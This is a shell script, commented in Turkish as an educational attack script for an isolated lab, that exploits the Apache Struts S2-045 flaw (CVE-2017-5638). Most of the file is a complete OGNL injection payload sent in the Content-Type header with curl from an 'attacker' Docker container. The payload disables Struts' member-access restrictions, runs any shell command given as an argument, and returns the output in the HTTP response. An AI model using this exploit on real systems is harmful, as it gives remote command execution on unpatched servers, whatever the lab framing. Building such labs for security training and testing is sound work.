#!/bin/sh
# Izole lab icin S2-045 (CVE-2017-5638) saldiri betigi. Yalnizca egitim amacli.
# Kullanim: bash lab/attack.sh "id"   ya da   bash lab/attack.sh "id; sleep 25"
DIR=$(dirname "$0")
CMD="${1:-id}"
PAYLOAD="%{(#nike='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS).(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container']).(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class)).(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear()).(#context.setMemberAccess(#dm)))).(#cmd='${CMD}').(#iswin=(@java.lang.System@getProperty('os.name').toLowerCase().contains('win'))).(#cmds=(#iswin?{'cmd.exe','/c',#cmd}:{'/bin/bash','-c',#cmd})).(#p=new java.lang.ProcessBuilder(#cmds)).(#p.redirectErrorStream(true)).(#process=#p.start()).(#ros=(@org.apache.struts2.ServletActionContext@getResponse().getOutputStream())).(@org.apache.commons.io.IOUtils@copy(#process.getInputStream(),#ros)).(#ros.flush())}"
sudo docker compose -f "$DIR/docker-compose.yml" exec -T attacker curl -s "http://nginx/" -H "Content-Type: ${PAYLOAD}"
